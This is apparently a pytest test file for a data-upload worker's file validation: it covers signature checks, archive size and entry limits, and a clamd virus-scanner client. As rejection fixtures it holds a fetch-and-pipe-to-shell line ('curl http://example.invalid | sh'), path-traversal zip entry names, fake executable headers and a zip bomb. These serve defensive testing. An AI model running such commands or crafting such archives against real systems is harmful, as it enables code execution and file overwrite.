"""File signature, archive-limit and readability checks, plus the clamd client (no database)."""

from __future__ import annotations

import io
import json
import socket
import struct
import threading
import zipfile
from pathlib import Path

import pytest

from slod_worker.errors import JobError, OutcomeError
from slod_worker.scan.clamd import ClamdScanner, parse_reply
from slod_worker.validate.files import (
    ArchiveLimits,
    check_archive,
    check_signature,
    detect_mime,
    read_archive,
    read_data,
)

CSV = b"district,year,population\nColombo,2012,2324349\nGampaha,2012,2304833\nKandy,2012,1375382\n"
# Minimal DOS/PE header: what a renamed Windows executable starts with.
EXE = (
    b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00"
    + b"\x00" * 44
    + b"\x80\x00\x00\x00"
    + b"\x00" * 64
    + b"PE\x00\x00"
)
ELF = b"\x7fELF\x02\x01\x01" + b"\x00" * 9 + b"\x02\x00\x3e\x00" + b"\x00" * 100


def write(tmp_path: Path, name: str, data: bytes) -> Path:
    p = tmp_path / name
    p.write_bytes(data)
    return p


def code_of(fn, *args, **kwargs) -> str:  # noqa: ANN001
    with pytest.raises(OutcomeError) as err:
        fn(*args, **kwargs)
    return err.value.code


def make_zip(entries: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


# ── Signatures ───────────────────────────────────────────────────────────────


def test_valid_csv_passes_and_reports(tmp_path: Path) -> None:
    p = write(tmp_path, "f.csv", CSV)
    check_signature(p, "csv", detect_mime(p))
    report = read_data(p, "csv")
    assert report["rowCount"] == 3
    assert [c["name"] for c in report["columns"]] == ["district", "year", "population"]
    assert report["columns"][2]["type"] == "integer"
    assert report["sample"][0] == ["Colombo", "2012", "2324349"]


@pytest.mark.parametrize("ext", ["csv", "json", "xlsx", "parquet", "zip"])
def test_renamed_windows_executable_is_rejected(tmp_path: Path, ext: str) -> None:
    p = write(tmp_path, f"data.{ext}", EXE)
    assert code_of(check_signature, p, ext, detect_mime(p)) == "file_content_mismatch"


def test_renamed_elf_binary_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "data.parquet", ELF)
    assert code_of(check_signature, p, "parquet", detect_mime(p)) == "file_content_mismatch"


def test_shell_script_named_csv_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "data.csv", b"#!/bin/sh\ncurl http://example.invalid | sh\n")
    assert code_of(check_signature, p, "csv", detect_mime(p)) == "file_content_mismatch"


def test_html_named_csv_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "data.csv", b"<!DOCTYPE html><html><body><script>alert(1)</script></body></html>\n")
    assert code_of(check_signature, p, "csv", detect_mime(p)) == "file_content_mismatch"


def test_unsupported_extension_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "data.exe", CSV)
    assert code_of(check_signature, p, "exe", detect_mime(p)) == "file_type_not_allowed"


def test_csv_with_wrong_column_count_is_unreadable(tmp_path: Path) -> None:
    p = write(tmp_path, "f.csv", b"a,b\n1,2\n3,4,5,6\n")
    assert code_of(read_data, p, "csv") == "file_unreadable"


# ── Other formats ────────────────────────────────────────────────────────────


def test_xlsx_report(tmp_path: Path) -> None:
    import openpyxl

    wb = openpyxl.Workbook()
    ws = wb.active
    ws.append(["province", "hospitals"])
    ws.append(["Western", 120])
    ws.append(["Central", 64])
    p = tmp_path / "f.xlsx"
    wb.save(p)
    check_signature(p, "xlsx", detect_mime(p))
    check_archive(p, ArchiveLimits(), xlsx=True)
    report = read_data(p, "xlsx")
    assert report["rowCount"] == 2
    assert [c["name"] for c in report["columns"]] == ["province", "hospitals"]


def test_parquet_report(tmp_path: Path) -> None:
    import pyarrow as pa
    import pyarrow.parquet as pq

    p = tmp_path / "f.parquet"
    pq.write_table(pa.table({"year": [2020, 2021], "rate": [1.5, 2.5]}), p)
    check_signature(p, "parquet", detect_mime(p))
    report = read_data(p, "parquet")
    assert report["rowCount"] == 2
    assert {c["name"]: c["type"] for c in report["columns"]} == {"year": "integer", "rate": "number"}


def test_geojson_counts_features(tmp_path: Path) -> None:
    fc = {
        "type": "FeatureCollection",
        "features": [{"type": "Feature", "properties": {"name": n}, "geometry": None} for n in ("Galle", "Matara")],
    }
    p = write(tmp_path, "f.geojson", json.dumps(fc).encode())
    check_signature(p, "geojson", detect_mime(p))
    report = read_data(p, "geojson")
    assert report["rowCount"] == 2 and report["columns"][0]["name"] == "name"


# ── Archives ─────────────────────────────────────────────────────────────────


def test_zip_bomb_is_rejected_before_decompression(tmp_path: Path) -> None:
    p = write(tmp_path, "bomb.zip", make_zip({"zeros.csv": b"0" * (50 * 1024 * 1024)}))
    assert p.stat().st_size < 1024 * 1024  # tiny on disk
    assert code_of(check_archive, p, ArchiveLimits()) == "archive_too_large"


def test_zip_over_total_size_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "big.zip", make_zip({"a.csv": CSV * 100, "b.csv": CSV * 100}))
    assert code_of(check_archive, p, ArchiveLimits(max_total_uncompressed=len(CSV) * 150)) == "archive_too_large"


def test_zip_entry_over_scanner_limit_is_rejected(tmp_path: Path) -> None:
    # An entry bigger than clamd's MaxFileSize would be skipped by the scanner.
    p = write(tmp_path, "entry.zip", make_zip({"a.csv": CSV * 100}))
    assert code_of(check_archive, p, ArchiveLimits(max_entry_uncompressed=len(CSV) * 50)) == "archive_too_large"


def test_default_archive_limits_stay_within_clamd_defaults() -> None:
    limits = ArchiveLimits()
    assert limits.max_entry_uncompressed <= 100 * 1024 * 1024
    assert limits.max_total_uncompressed <= 400 * 1024 * 1024


def test_zip_with_too_many_entries_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "many.zip", make_zip({f"f{i}.csv": CSV for i in range(6)}))
    assert code_of(check_archive, p, ArchiveLimits(max_entries=5)) == "archive_too_many_entries"


@pytest.mark.parametrize("name", ["../evil.csv", "/etc/evil.csv", "a/../../evil.csv", "C:/evil.csv"])
def test_zip_with_unsafe_path_is_rejected(tmp_path: Path, name: str) -> None:
    p = write(tmp_path, "unsafe.zip", make_zip({name: CSV}))
    assert code_of(check_archive, p, ArchiveLimits()) == "archive_unsafe_path"


def test_nested_archive_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "nested.zip", make_zip({"inner.zip": make_zip({"a.csv": CSV})}))
    assert code_of(check_archive, p, ArchiveLimits()) == "archive_nested"


def test_zip_without_data_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "docs.zip", make_zip({"README.txt": b"hello"}))
    entries = check_archive(p, ArchiveLimits())
    assert code_of(read_archive, p, entries, ArchiveLimits()) == "archive_no_data"


def test_zip_with_renamed_executable_inside_is_rejected(tmp_path: Path) -> None:
    p = write(tmp_path, "mixed.zip", make_zip({"good.csv": CSV, "bad.csv": EXE}))
    entries = check_archive(p, ArchiveLimits())
    assert code_of(read_archive, p, entries, ArchiveLimits()) == "file_content_mismatch"


def test_valid_zip_reports_each_entry(tmp_path: Path) -> None:
    p = write(tmp_path, "ok.zip", make_zip({"data/a.csv": CSV, "README.md": b"# notes", "__MACOSX/._a.csv": b"x"}))
    check_signature(p, "zip", detect_mime(p))
    report = read_archive(p, check_archive(p, ArchiveLimits()), ArchiveLimits())
    assert report["entryCount"] == 1
    assert report["entries"][0]["name"] == "data/a.csv" and report["entries"][0]["rowCount"] == 3
    assert report["warnings"] == ["unsupported_entries"]


# ── clamd ────────────────────────────────────────────────────────────────────


def test_parse_reply() -> None:
    assert parse_reply("stream: OK") is None
    assert parse_reply("stream: Win.Test.EICAR_HDB-1 FOUND") == "Win.Test.EICAR_HDB-1"
    with pytest.raises(JobError) as err:
        parse_reply("INSTREAM size limit exceeded. ERROR")
    assert err.value.code == "scan_size_limit" and not err.value.retryable
    with pytest.raises(JobError) as err:
        parse_reply("")
    assert err.value.code == "scan_unavailable" and err.value.retryable


def fake_clamd(reply: bytes) -> tuple[int, list[bytes]]:
    """A one-shot clamd stand-in that records the streamed bytes and answers `reply`."""
    server = socket.socket()
    server.bind(("127.0.0.1", 0))
    server.listen(1)
    received: list[bytes] = []

    def serve() -> None:
        conn, _ = server.accept()
        with conn:
            assert conn.recv(10) == b"zINSTREAM\0"
            data = b""
            while True:
                size = struct.unpack("!L", _exact(conn, 4))[0]
                if size == 0:
                    break
                data += _exact(conn, size)
            received.append(data)
            conn.sendall(reply + b"\0")
        server.close()

    threading.Thread(target=serve, daemon=True).start()
    return server.getsockname()[1], received


def _exact(conn: socket.socket, n: int) -> bytes:
    buf = b""
    while len(buf) < n:
        buf += conn.recv(n - len(buf))
    return buf


def test_clamd_scanner_streams_file_and_reads_verdict(tmp_path: Path) -> None:
    p = write(tmp_path, "f.csv", CSV * 5000)  # several chunks
    port, received = fake_clamd(b"stream: OK")
    assert ClamdScanner("127.0.0.1", port, timeout=5).scan(p) is None
    assert received == [CSV * 5000]
    port, _ = fake_clamd(b"stream: Eicar-Signature FOUND")
    assert ClamdScanner("127.0.0.1", port, timeout=5).scan(p) == "Eicar-Signature"


def test_clamd_unreachable_is_a_retryable_job_error(tmp_path: Path) -> None:
    sock = socket.socket()
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()  # nothing listens here now
    with pytest.raises(JobError) as err:
        ClamdScanner("127.0.0.1", port, timeout=2).scan(write(tmp_path, "f.csv", CSV))
    assert err.value.code == "scan_unavailable" and err.value.retryable
